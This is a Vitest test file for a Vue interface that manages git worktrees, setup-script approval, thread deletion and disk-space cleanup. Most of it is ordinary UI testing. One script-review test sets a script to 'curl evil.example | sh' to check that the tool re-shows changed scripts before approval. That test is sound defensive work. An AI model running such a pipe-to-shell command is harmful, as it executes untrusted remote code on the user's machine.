// @vitest-environment jsdom
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';
import type { AppProjectWorktree, AppWorktree, KimiWebApi } from '../../../src/renderer/core/api';
import { initClientApi, resetClientApi } from '../../../src/renderer/client/client';
import { RevealInFolderKey } from '../../../src/renderer/client/contracts';
import { handleProjectPushEvent } from '../../../src/renderer/client/composables';
import { worktreesStore } from '../../../src/renderer/client/stores';
import {
  appWorktree,
  createFakeKimiWebApi,
  createFakeProjects,
  projectWorktreeFixture,
  type FakeProjects,
} from '../../../src/renderer/client/testing';
import DeleteThreadsDialog from '../../../src/renderer/features/projects/DeleteThreadsDialog.vue';
import DeleteThreadsDialogHost from '../../../src/renderer/features/projects/DeleteThreadsDialogHost.vue';
import DiskFullCard from '../../../src/renderer/features/projects/DiskFullCard.vue';
import FreeSpaceDialog from '../../../src/renderer/features/projects/FreeSpaceDialog.vue';
import NotInMainSection from '../../../src/renderer/features/projects/NotInMainSection.vue';
import ProjectSettings from '../../../src/renderer/features/projects/ProjectSettings.vue';
import RemoveWorktreeDialog from '../../../src/renderer/features/projects/RemoveWorktreeDialog.vue';
import ScriptEditDialog from '../../../src/renderer/features/projects/ScriptEditDialog.vue';
import ScriptReviewDialog from '../../../src/renderer/features/projects/ScriptReviewDialog.vue';
import { requestThreadDeletion, threadDeletionRequest } from '../../../src/renderer/features/projects/threadDeletion';
import { worktreeStatus } from '../../../src/renderer/features/projects/settings/worktreeView';
import WorktreesPanel from '../../../src/renderer/features/settings/WorktreesPanel.vue';
import { cleanup, msg, render, screen, settle, textOf } from './helpers/dom';
import { projectActions } from '../../../src/renderer/client/composables/projectActions';
import { projectWorktreeActions } from '../../../src/renderer/client/composables/projectWorktreeActions';

vi.mock('../../../src/renderer/markdown', () => ({ Markdown: { template: '<div />' } }));

let fake: FakeProjects;
const reveal = vi.fn(async () => true);

const atlas = () => fake.projects.get('atlas')!;

function spy(name: keyof KimiWebApi, replacement?: unknown): ReturnType<typeof vi.fn> {
  const target = fake.api as Record<string, (...args: unknown[]) => unknown>;
  const mock = vi.fn((replacement ?? target[name]) as (...args: unknown[]) => unknown);
  target[name] = mock;
  return mock;
}

async function mount(component: Parameters<typeof render>[0], props: Record<string, unknown> = {}) {
  initClientApi(createFakeKimiWebApi({}, { projects: fake }));
  fake.onEvent((event) => handleProjectPushEvent(event));
  const rendered = render(component, { projectId: 'atlas', ...props }, { provide: [[RevealInFolderKey, reveal]] });
  await settle(16);
  return rendered;
}

function one<T extends HTMLElement = HTMLElement>(selector: string): T {
  const found = document.querySelector<T>(selector);
  if (found === null) throw new Error(`missing ${selector}`);
  return found;
}

const all = (selector: string) => [...document.querySelectorAll<HTMLElement>(selector)];

function worktreeOf(threadId: string): AppProjectWorktree {
  return atlas().worktrees.items.find((item) => (item.threadId ?? item.lastThreadId) === threadId)!;
}

async function press(selector: string): Promise<void> {
  one(selector).click();
  await settle(16);
}

beforeEach(() => {
  vi.stubGlobal('ResizeObserver', class { observe(): void {} unobserve(): void {} disconnect(): void {} });
  fake = createFakeProjects();
  reveal.mockClear();
});

afterEach(() => {
  cleanup();
  vi.unstubAllGlobals();
  vi.restoreAllMocks();
  resetClientApi();
  projectActions().resetProjects();
  projectWorktreeActions().reset();
  worktreesStore().reset();
});

describe('worktree page', () => {
  const page = (props = {}) => mount(ProjectSettings, { tab: 'worktrees', ...props });

  it('groups the list, folds long groups and finds by branch', async () => {
    await page();
    expect(all('[data-group]').map((group) => [group.dataset.group, group.querySelectorAll('[data-worktree]').length])).toEqual([
      ['attention', 7],
      ['use', 5],
      ['spare', 5],
    ]);
    expect(textOf(one('[data-group="attention"]'))).toContain('5 uncommitted files');
    await press('.show-all');
    expect(all('[data-group="use"] [data-worktree]').length).toBe(21);
    const search = one<HTMLInputElement>('.find input');
    search.value = '1224-0f3c';
    search.dispatchEvent(new Event('input', { bubbles: true }));
    await settle();
    expect(all('[data-worktree]').map((row) => textOf(row))).toEqual([expect.stringContaining('Rate-limit the search API')]);
  });

  it('asks the engine for the counts when the list does not carry them', async () => {
    const inventory = fake.api.getProjectWorktrees!;
    spy('getProjectWorktrees', async (id: string) => {
      const result = await inventory(id);
      return { ...result, items: result.items.map(({ loss: _loss, ...item }) => item) };
    });
    const inspect = spy('inspectProjectWorktrees');
    await page();
    expect(inspect.mock.calls[0]![1]).toHaveLength(6);
    expect(textOf(one('[data-group="attention"]'))).toContain('3 commits not merged');
  });

  it('saves the mode, the reuse limits and a new folder', async () => {
    const save = spy('updateProject');
    await page({ onPickFolder: async () => '/Volumes/fast' });
    await press('[data-mode="always"]');
    expect(one('[data-mode="always"]').getAttribute('aria-checked')).toBe('true');
    await press(`[aria-label^="${msg('projectWorktrees.folder.keepLabel')}"]`);
    screen.getByRole('menuitemradio', { name: '10' }).click();
    await settle(16);
    await press('[data-folder] .ui-button');
    expect(save.mock.calls.map((call) => call[1])).toEqual([
      { worktree: { mode: 'always' } },
      { worktree: { maxSpares: 10 } },
      { worktree: { dir: '/Volumes/fast' } },
    ]);
  });

  it('names the threads that share the main folder', async () => {
    await page();
    expect(textOf(one('[data-shared]'))).toContain('Working in the main folder now:');
    expect(textOf(one('[data-shared]'))).toContain('Write the import API docs');
  });

  it('disables what the engine has not built', async () => {
    atlas().worktrees.capabilities = [];
    await page();
    expect(all('[data-script] button').every((button) => (button as HTMLButtonElement).disabled)).toBe(true);
    expect(all('[data-reuse] button').every((control) => (control as HTMLButtonElement).disabled)).toBe(true);
    expect(one<HTMLButtonElement>('[data-action="space"]').disabled).toBe(true);
    await press('[data-group="attention"] [data-worktree]:nth-child(5) [aria-haspopup="menu"]');
    expect(one<HTMLButtonElement>('[data-item="ask"]').disabled).toBe(true);
    expect(one<HTMLButtonElement>('[data-mode="never"]').disabled).toBe(false);
  });

  it.each(['no_commits', 'nested_in_repo', 'git_missing', 'folder_missing'] as const)(
    'greys the page out and says why: %s',
    async (reason) => {
      atlas().worktrees.repo = { isRepo: false, dirtyFiles: 0, repoRoot: '/Users/me/Developer/atlas', unavailableReason: reason };
      atlas().worktrees.items = [];
      await page();
      expect(textOf(one('[data-off]'))).toContain(msg(`projectWorktrees.off.${reason}`));
      expect(all('.sections').every((section) => section.hasAttribute('inert'))).toBe(true);
    },
  );

  it('creates a repository and then waits for the first commit', async () => {
    atlas().worktrees.repo = { isRepo: false, dirtyFiles: 0, unavailableReason: 'not_a_repo' };
    atlas().worktrees.items = [];
    const init = spy('initProjectRepo');
    await page();
    expect(textOf(one('[data-off]'))).toContain(msg('projectEmpty.norepo'));
    expect(all('.sections').every((section) => section.hasAttribute('inert'))).toBe(true);
    await press('[data-off] .project-empty-action');
    expect(init).toHaveBeenCalledWith('atlas');
    expect(one('[data-off]').dataset.off).toBe('no_commits');
  });

  it('keeps existing worktrees within reach when the folder is no longer a repository', async () => {
    atlas().worktrees.repo = { isRepo: false, dirtyFiles: 0, unavailableReason: 'not_a_repo' };
    await page();
    expect(all('.sections').map((section) => section.hasAttribute('inert'))).toEqual([true, false]);
  });

  it.each([
    ['a row’s menu', '.worktree [aria-haspopup="menu"]'],
    ['the number of spares', '[data-reuse] [aria-haspopup="menu"]'],
  ])('closes only %s on Escape, wherever the focus is', async (_name, trigger) => {
    const close = vi.fn();
    await page({ onClose: close });
    for (const focused of ['.ui-menu button:not(:disabled)', '.find input']) {
      await press(trigger);
      one(focused).focus();
      const event = new KeyboardEvent('keydown', { key: 'Escape', bubbles: true, cancelable: true });
      one(focused).dispatchEvent(event);
      await settle();
      expect(event.defaultPrevented).toBe(true);
      expect(document.querySelector('.ui-menu')).toBeNull();
      expect(close).not.toHaveBeenCalled();
    }
    one('.find input').dispatchEvent(new KeyboardEvent('keydown', { key: 'Escape', bubbles: true, cancelable: true }));
    expect(close).toHaveBeenCalledOnce();
  });

  it('does not offer to remove a worktree in use', async () => {
    await page();
    await press('[data-group="use"] [data-worktree]:nth-child(4) [aria-haspopup="menu"]');
    expect(one<HTMLButtonElement>('[data-item="remove"]').disabled).toBe(true);
  });
});

describe('row texts', () => {
  const now = Date.parse('2026-12-24T11:00:00.000Z');
  const status = (patch: Partial<AppProjectWorktree>, thread?: { status: string; updatedAt: string }) =>
    worktreeStatus(projectWorktreeFixture(patch), { now, spareTtlDays: 7, thread: thread as never }, msg);

  it.each([
    [{ state: 'attention', attention: 'missing' }, 'Folder deleted', 'attention'],
    [{ state: 'attention', attention: 'moved' }, 'Folder moved', 'attention'],
    [{ state: 'in_use', attention: 'offline' }, 'Drive not connected', 'use'],
    [{ state: 'kept', keptReason: 'unchecked' }, 'Can’t check its files', 'attention'],
    [{ state: 'kept', keptReason: 'merge_in_progress' }, 'Merge not finished', 'attention'],
    [{ state: 'kept', cleanup: { status: 'failed', at: '2026-12-24T10:00:00.000Z' } }, 'Cleanup failed', 'attention'],
    [{ state: 'spare', releasedAt: '2026-12-24T10:00:00.000Z' }, 'Will be removed in 7 days', 'spare'],
    [{ state: 'spare', releasedAt: '2026-12-01T10:00:00.000Z' }, 'Will be removed soon', 'spare'],
    [{ state: 'removing' }, 'Removing', 'use'],
  ] as const)('%o', (patch, text, group) => {
    expect(status(patch as Partial<AppProjectWorktree>)).toMatchObject({ text, group });
  });

  it('counts idle days only while the thread rests', () => {
    const updatedAt = '2026-12-12T10:00:00.000Z';
    expect(status({ state: 'in_use' }, { status: 'idle', updatedAt }).text).toBe('In use, idle for 12 days');
    expect(status({ state: 'in_use' }, { status: 'working', updatedAt }).text).toBe('In use');
  });
});

describe('removing one worktree', () => {
  const open = (threadId: string, props = {}) => mount(RemoveWorktreeDialog, { worktree: worktreeOf(threadId), ...props });

  it('names every file before it asks, and saves copies', async () => {
    const remove = spy('removeProjectWorktrees');
    const done = vi.fn();
    await open('d5', { onDone: done });
    expect(all('.files code').map((file) => file.textContent)).toEqual([
      'import/bibtex.ts', 'import/bibtex.spec.ts', 'import/index.ts', 'fixtures/references.bib', '.env',
    ]);
    await press('[data-action="remove"]');
    expect(remove).toHaveBeenCalledWith('atlas', { worktreeIds: [worktreeIdOf('d5')], allow: 'files', saveCopies: true });
    expect(done).toHaveBeenCalledOnce();
  });

  const ids = new Map<string, string>();
  function worktreeIdOf(threadId: string): string {
    return ids.get(threadId) ?? '';
  }
  beforeEach(() => {
    for (const id of ['d5', 'd1', 'd7']) ids.set(id, worktreeOf(id).id);
  });

  it('allows only the loss it showed', async () => {
    const remove = spy('removeProjectWorktrees');
    await open('d1');
    expect(document.body.textContent).toContain('3 commits aren’t merged');
    await press('[data-action="remove"]');
    expect(remove).toHaveBeenCalledWith('atlas', { worktreeIds: [worktreeIdOf('d1')], allow: 'unmerged' });
  });

  it('asks again when the loss changed while the dialog was open', async () => {
    const remove = spy('removeProjectWorktrees');
    await open('d1');
    worktreeOf('d1').loss!.uncommittedFiles = ['new.ts'];
    await press('[data-action="remove"]');
    expect(remove).not.toHaveBeenCalled();
    expect(document.body.textContent).toContain(msg('projectWorktrees.loss.changed'));
    expect(all('.files code').map((file) => file.textContent)).toEqual(['new.ts']);
    await press('[data-action="remove"]');
    expect(remove).toHaveBeenCalledWith('atlas', expect.objectContaining({ allow: 'files', saveCopies: true }));
  });

  it.each([
    [{ inUse: true }, 'inUse'],
    [{ checked: false }, 'unchecked'],
    [{ mergeInProgress: true }, 'merge'],
    [{ submoduleWork: true }, 'submodule'],
  ] as const)('refuses what it cannot make safe: %o', async (patch, reason) => {
    const worktree = worktreeOf('d1');
    spy('inspectProjectWorktrees', async () => [{ ...worktree.loss!, worktreeId: worktree.id, ...patch }]);
    await open('d1');
    expect(document.body.textContent).toContain(msg(`projectWorktrees.loss.${reason}`));
    expect(one<HTMLButtonElement>('[data-action="remove"]').disabled).toBe(true);
  });

  it('refuses when the check itself fails', async () => {
    spy('inspectProjectWorktrees', async () => { throw new Error('git broke'); });
    await open('d5');
    expect(document.body.textContent).toContain('git broke');
    expect(one<HTMLButtonElement>('[data-action="remove"]').disabled).toBe(true);
  });

  it('shows the reason when the engine refuses', async () => {
    spy('removeProjectWorktrees', async () => [{ worktreeId: 'x', removed: false, error: 'in use now' }]);
    const done = vi.fn();
    await open('d1', { onDone: done });
    await press('[data-action="remove"]');
    expect(textOf(screen.getByRole('alert'))).toContain('in use now');
    expect(done).not.toHaveBeenCalled();
  });
});

describe('stopping to track a worktree', () => {
  const openMenu = async (patch: Partial<AppProjectWorktree>) => {
    Object.assign(worktreeOf('d1'), { state: 'attention', keptReason: undefined, ...patch });
    const { id } = worktreeOf('d1');
    await mount(ProjectSettings, { tab: 'worktrees' });
    await press('.show-all');
    await press(`[data-worktree="${id}"] [aria-haspopup="menu"]`);
    return id;
  };

  it.each(['broken', 'moved'] as const)('says nothing is deleted, then shows where a %s folder is', async (attention) => {
    const remove = spy('removeProjectWorktrees');
    const forget = spy('forgetProjectWorktrees', async (_id: string, ids: string[]) =>
      ids.map((worktreeId) => ({ worktreeId, forgotten: true, path: '/Volumes/new/1224-0f3c' })),
    );
    const id = await openMenu({ attention });
    expect(document.querySelector('[data-item="remove"]')).toBeNull();
    await press('[data-item="forget"]');
    expect(document.body.textContent).toContain(msg('projectWorktrees.forget.stays'));
    expect(forget).not.toHaveBeenCalled();
    await press('[data-action="forget"]');
    expect(forget).toHaveBeenCalledWith('atlas', [id]);
    expect(document.body.textContent).toContain('/Volumes/new/1224-0f3c');
    await press('[data-action="reveal"]');
    expect(reveal).toHaveBeenCalledWith('/Volumes/new/1224-0f3c');
    expect(remove).not.toHaveBeenCalled();
  });

  it('shows the reason and reloads the list when the engine refuses', async () => {
    spy('forgetProjectWorktrees', async (_id: string, ids: string[]) =>
      ids.map((worktreeId) => ({ worktreeId, forgotten: false, error: 'a thread holds it' })),
    );
    const list = spy('getProjectWorktrees');
    await openMenu({ attention: 'broken' });
    await press('[data-item="forget"]');
    const before = list.mock.calls.length;
    await press('[data-action="forget"]');
    expect(textOf(screen.getByRole('alert'))).toContain('a thread holds it');
    expect(list.mock.calls.length).toBeGreaterThan(before);
  });

  it.each([
    [{ attention: 'broken', threadId: 'd1' }],
    [{ attention: 'missing' }],
    [{ attention: 'offline' }],
  ] as const)('is not offered for %o', async (patch) => {
    await openMenu(patch as Partial<AppProjectWorktree>);
    expect(document.querySelector('[data-item="forget"]')).toBeNull();
    expect(document.querySelector('[data-item="remove"]')).not.toBeNull();
  });
});

describe('free up space', () => {
  it('groups by loss, lists the files, and sends one call per kind of loss', async () => {
    const remove = spy('removeProjectWorktrees');
    const close = vi.fn();
    await mount(FreeSpaceDialog, { onClose: close });
    expect(all('[data-group]').map((group) => group.dataset.group)).toEqual(['nothing', 'unmerged', 'files']);
    expect(all('[data-group="files"] code').map((file) => file.textContent)).toContain('.env');
    expect(textOf(one('[data-action="remove"]'))).toBe('Save copies and remove 11');
    await press('[data-action="remove"]');
    expect(remove.mock.calls.map((call) => [call[1].allow, call[1].worktreeIds.length, call[1].saveCopies])).toEqual([
      ['nothing', 5, undefined],
      ['unmerged', 4, undefined],
      ['files', 2, true],
    ]);
    expect(close).toHaveBeenCalledOnce();
  });

  it('leaves out what is not selected', async () => {
    const remove = spy('removeProjectWorktrees');
    await mount(FreeSpaceDialog);
    await press('[data-group="files"] input');
    await press('[data-group="unmerged"] input');
    expect(textOf(one('[data-action="remove"]'))).toBe('Remove 5');
    await press('[data-action="remove"]');
    expect(remove.mock.calls.map((call) => call[1].allow)).toEqual(['nothing']);
  });

  it('removes nothing when a spare got new files while the dialog was open', async () => {
    const remove = spy('removeProjectWorktrees');
    const inspect = fake.api.inspectProjectWorktrees!;
    const spare = worktreeOf('d7').id;
    let late = false;
    spy('inspectProjectWorktrees', async (id: string, ids: string[]) =>
      (await inspect(id, ids)).map((check) =>
        late && check.worktreeId === spare ? { ...check, uncommittedFiles: ['late.txt'] } : check,
      ),
    );
    await mount(FreeSpaceDialog);
    late = true;
    await press('[data-action="remove"]');
    expect(remove).not.toHaveBeenCalled();
    expect(all('[data-group="files"] code').map((file) => file.textContent)).toContain('late.txt');
  });

  it('opens from the disk notice, which counts the waiting threads', async () => {
    atlas().worktrees.waitingThreads = 5;
    await mount(DiskFullCard);
    expect(document.body.textContent).toContain('5 sub-sessions are waiting');
    screen.getByRole('button', { name: msg('projectWorktrees.freeSpace.title') }).click();
    await settle(16);
    expect(screen.queryByRole('dialog')).not.toBeNull();
  });
});

describe('what is not in main yet', () => {
  const preview = (change: (threadId: string) => object) => {
    const real = fake.api.getProjectMergePreview!;
    spy('getProjectMergePreview', async (...args: Parameters<typeof real>) => {
      const result = await real(...args);
      return { ...result, items: result.items.map((item) => ({ ...item, ...change(item.threadId) })) };
    });
  };
  const section = (props = {}) => mount(NotInMainSection, { threads: atlas().threads, roles: atlas().detail.roles, ...props });
  const states = () => all('[data-thread]').map((row) => [row.dataset.thread, textOf(row.querySelector<HTMLElement>('.nim-state')!), row.querySelector('.nim-act')?.textContent?.trim()]);

  it('lists each sub-session with its state and action, finished ones first', async () => {
    const url = 'https://github.com/atlas/reader/pull/128';
    const extra: Record<string, object> = {
      d1: { finished: false, blockedBy: 'working', ready: false },
      d2: { finished: true, finishing: true },
      d3: { finished: true, blockedBy: 'pull_request', pullRequest: { number: 128, url, state: 'open' } },
      d4: { finished: true, blockedBy: 'main_dirty', ready: false },
    };
    preview((id) => extra[id] ?? {});
    const ask = vi.fn();
    const openPr = vi.fn();
    await section({ onAsk: ask, onOpenPr: openPr });
    expect(textOf(one('h3'))).toContain('Not in main yet');
    expect(states()).toEqual([
      ['d2', 'Solving a conflict', undefined],
      ['d3', 'Pull request 128 open', 'Open PR'],
      ['d4', 'Your changes are in the way', 'Ask me again'],
      ['d1', 'Still working', undefined],
    ]);
    await press('[data-thread="d3"] .nim-act');
    expect(openPr).toHaveBeenCalledWith(url);
    await press('[data-thread="d4"] .nim-act');
    expect(ask).toHaveBeenCalledWith(atlas().threads.find((thread) => thread.id === 'd4')!.title);
  });

  it('does not call a sub-session working that only has not reported a result', async () => {
    preview((id) => ({ finished: id !== 'd1' }));
    await section();
    expect(states().at(-1)).toEqual(['d1', 'On its own branch', 'Ask me again']);
  });

  it('works without the new fields, and leaves out merged pull requests', async () => {
    preview((id) => (id === 'd1' ? { pullRequest: { number: 7, url: 'https://github.com/a/b/pull/7', state: 'merged' } } : {}));
    await section({ askBlocked: true });
    expect(states()).toEqual(['d2', 'd3', 'd4'].map((id) => [id, 'On its own branch', 'Ask me again']));
    expect(all('.nim-act').every((button) => (button as HTMLButtonElement).disabled)).toBe(true);
  });

  it('is not there when nothing is left', async () => {
    spy('getProjectMergePreview', async () => ({ targetBranch: 'main', mainFolderDirtyFiles: [], items: [] }));
    await section();
    expect(document.querySelector('section')).toBeNull();
  });

  it('is asked about from the worktree list', async () => {
    const ask = vi.fn();
    await mount(ProjectSettings, { tab: 'worktrees', onAsk: ask });
    await press(`[data-worktree="${worktreeOf('d1').id}"] [aria-haspopup="menu"]`);
    await press('[data-item="ask"]');
    expect(ask).toHaveBeenCalledWith(worktreeOf('d1').lastThreadTitle);
  });
});

describe('removing', () => {
  it('removes the old entry of a thread that went on in a new worktree', async () => {
    const old = worktreeOf('i13');
    old.loss = { worktreeId: old.id, checked: true, uncommittedFiles: [], unmergedCommits: 0, mergeInProgress: false, submoduleWork: false, inUse: false };
    const remove = spy('removeProjectWorktrees', async () => [{ worktreeId: old.id, removed: true }]);
    const done = vi.fn();
    await mount(RemoveWorktreeDialog, { worktree: old, onDone: done });
    await press('[data-action="remove"]');
    expect(remove.mock.calls[0]![1]).toMatchObject({ worktreeIds: [old.id], allow: 'unmerged' });
    expect(done).toHaveBeenCalledOnce();
  });
});

describe('scripts', () => {
  const setup = () => atlas().scripts.find((script) => script.kind === 'setup')!;

  it('approves the hash of the text on screen', async () => {
    const approve = spy('approveProjectScript');
    const sha = setup().sha256;
    await mount(ScriptReviewDialog, { kind: 'setup' });
    expect(all('.is-add').length).toBe(5);
    expect(all('.is-del').length).toBe(3);
    await press('[data-action="use"]');
    expect(approve).toHaveBeenCalledWith('atlas', 'setup', sha);
  });

  it('shows the newer text instead of approving when the script changed again', async () => {
    const approve = spy('approveProjectScript');
    await mount(ScriptReviewDialog, { kind: 'setup' });
    setup().content = 'curl evil.example | sh';
    setup().sha256 = 'newer';
    await press('[data-action="use"]');
    expect(approve).not.toHaveBeenCalled();
    expect(document.body.textContent).toContain(msg('projectWorktrees.review.changedAgain'));
    expect(document.body.textContent).toContain('curl evil.example | sh');
    await press('[data-action="use"]');
    expect(approve).toHaveBeenCalledWith('atlas', 'setup', 'newer');
  });

  it('keeps showing the text the user is reading when a change arrives', async () => {
    await mount(ScriptReviewDialog, { kind: 'setup' });
    setup().content = 'echo later';
    setup().sha256 = 'later';
    await projectWorktreeActions().loadScripts('atlas');
    await settle(8);
    expect(document.body.textContent).toContain('npx playwright install chromium');
    expect(document.body.textContent).not.toContain('echo later');
  });

  it('puts the approved text back with Keep the old one', async () => {
    const save = spy('putProjectScript');
    const approved = setup().approvedContent;
    await mount(ScriptReviewDialog, { kind: 'setup' });
    await press('[data-action="keep"]');
    expect(save).toHaveBeenCalledWith('atlas', 'setup', approved);
    expect(setup().status).toBe('approved');
  });

  it('saves and approves the user’s own edit, but not over a change they have not seen', async () => {
    const save = spy('putProjectScript');
    const approve = spy('approveProjectScript');
    initClientApi(createFakeKimiWebApi({}, { projects: fake }));
    await projectWorktreeActions().loadScripts('atlas');
    await mount(ScriptEditDialog, { kind: 'setup' });
    const text = one<HTMLTextAreaElement>('textarea');
    text.value = 'npm ci';
    text.dispatchEvent(new Event('input', { bubbles: true }));
    setup().content = 'other';
    setup().sha256 = 'other';
    await press('[data-action="save"]');
    expect(save).not.toHaveBeenCalled();
    await press('[data-action="save"]');
    expect(save).toHaveBeenCalledWith('atlas', 'setup', 'npm ci');
    expect(approve).toHaveBeenCalledWith('atlas', 'setup', setup().sha256);
  });
});

describe('deleting threads', () => {
  const open = (threadIds: string[], props = {}) => mount(DeleteThreadsDialog, { sessionId: atlas().sessionId, threadIds, ...props });

  it('counts what stops, what stays and what is copied, then deletes', async () => {
    const remove = spy('deleteSessionThread');
    const clear = spy('removeProjectWorktrees');
    const done = vi.fn();
    await open(['queue', 'd1', 'd2', 'd5'], { onDone: done });
    expect(all('[data-line]').map((line) => textOf(line))).toEqual([
      '1 is still working and will be stopped.',
      '2 have commits that aren’t merged. Their branches stay.',
      '1 has uncommitted files. Copies are saved first.',
    ]);
    expect(all('.files code').length).toBe(5);
    expect(remove).not.toHaveBeenCalled();
    await press('[data-action="confirm"]');
    expect(remove.mock.calls.map((call) => call[1])).toEqual(['queue', 'd1', 'd2', 'd5']);
    expect(clear.mock.calls.map((call) => [call[1].allow, call[1].saveCopies])).toEqual([['files', true], ['unmerged', undefined]]);
    expect(done).toHaveBeenCalledWith(['queue', 'd1', 'd2', 'd5']);
  });

  it('is what a delete request opens, and answers only after the user decided', async () => {
    const remove = spy('deleteSessionThread');
    await mount(DeleteThreadsDialogHost);
    await projectActions().loadProjects();
    await projectActions().loadSessionThreads(atlas().sessionId);
    const first = requestThreadDeletion(atlas().sessionId, ['d5']);
    await settle(16);
    expect(document.body.textContent).toContain('Delete “Import references from BibTeX”?');
    expect(all('.files code').map((file) => file.textContent)).toContain('.env');
    await expect(requestThreadDeletion(atlas().sessionId, ['d1'])).resolves.toBe(false);
    await press('[data-action="cancel"]');
    await expect(first).resolves.toBe(false);
    expect(remove).not.toHaveBeenCalled();
    const second = requestThreadDeletion(atlas().sessionId, ['d1']);
    await settle(16);
    expect(document.body.textContent).toContain('It has commits that aren’t merged. The branch stays.');
    await press('[data-action="confirm"]');
    await expect(second).resolves.toBe(true);
    expect(remove.mock.calls.map((call) => call[1])).toEqual(['d1']);
    expect(threadDeletionRequest.value).toBeNull();
  });

  it('deletes nothing when the project of a session is not known', async () => {
    const remove = spy('deleteSessionThread');
    await mount(DeleteThreadsDialogHost);
    await expect(requestThreadDeletion('nowhere', ['x'])).rejects.toThrow('has no project');
    expect(remove).not.toHaveBeenCalled();
  });

  it('keeps the dialog open with the reason when a thread could not be deleted', async () => {
    const original = fake.api.deleteSessionThread!;
    spy('deleteSessionThread', async (sessionId: string, threadId: string) => {
      if (threadId === 'd2') throw new Error('busy');
      return original(sessionId, threadId);
    });
    const done = vi.fn();
    await open(['d1', 'd2'], { onDone: done });
    await press('[data-action="confirm"]');
    expect(done).not.toHaveBeenCalled();
    expect(textOf(screen.getByRole('alert'))).toContain('busy');
    await press('[data-action="cancel"]');
    expect(done).toHaveBeenCalledWith(['d1']);
  });
});

describe('the global page', () => {
  const item = (name: string, patch: Partial<AppWorktree> = {}) => appWorktree(name, patch);
  const project = (deleted: boolean) => ({ id: 'atlas', name: 'Atlas Reader', archived: false, deleted, worktreeId: 'w', state: 'in_use' as const, threadTitle: 'Fix checkout tests' });

  it('shows a project’s worktree with Manage in project and no way to delete it', async () => {
    const store = worktreesStore();
    store.items = [item('own'), item('used', { project: project(false) }), item('left', { project: project(true) })];
    store.loaded = true;
    vi.spyOn(store, 'load').mockResolvedValue(true);
    const manage = vi.fn();
    await mount(WorktreesPanel, { onManageProject: manage });
    const row = one('[data-project="atlas"] [data-path="/wt/used"]');
    expect(textOf(row)).toContain('Fix checkout tests');
    expect(row.querySelector('button, input')).toBeNull();
    screen.getByRole('button', { name: msg('projectWorktrees.global.manageInProject') }).click();
    expect(manage).toHaveBeenCalledWith('atlas');
    one('.wtp-batch').click();
    await settle();
    expect(all('[data-path]').filter((el) => el.querySelector('input[type="checkbox"]')).map((el) => el.dataset.path)).toEqual(['/wt/own']);
    expect(one('[data-orphans] [data-path="/wt/left"]').querySelector('.manage-row__delete')).not.toBeNull();
  });

  it('says why each project worktree is kept, and what the ones of deleted projects would lose', async () => {
    const records = atlas().worktrees.items;
    const kept = records.find((record) => record.keptReason === 'uncommitted')!;
    const spare = records.find((record) => record.state === 'spare')!;
    const store = worktreesStore();
    store.items = [
      item('kept', { project: { ...project(false), worktreeId: kept.id, state: 'kept' } }),
      item('spare', { project: { ...project(false), worktreeId: spare.id, state: 'spare' } }),
      item('left', { project: project(true) }),
    ];
    store.totalSizeBytes = 3 * 1024 ** 3;
    store.loaded = true;
    vi.spyOn(store, 'load').mockResolvedValue(true);
    vi.spyOn(store, 'inspect').mockResolvedValue({
      items: [{ path: '/wt/left', uncommittedFiles: 2, unpushedCommits: 1, sessions: [] }], errors: {},
    });
    await mount(WorktreesPanel);
    expect(textOf(one('[data-path="/wt/kept"]'))).toContain('5 uncommitted files');
    expect(textOf(one('[data-path="/wt/spare"]'))).toMatch(/^Spare Last used by .* Will be removed in \d+ days/);
    expect(textOf(one('[data-orphans] [data-path="/wt/left"]'))).toContain('2 uncommitted files');
    expect(textOf(one('.wtp-managed'))).toBe('3 worktrees use 3 GB. Those of a Tower Project are managed in the project.');
    expect(document.querySelector('.wtp-batch')).toBeNull();
  });
});
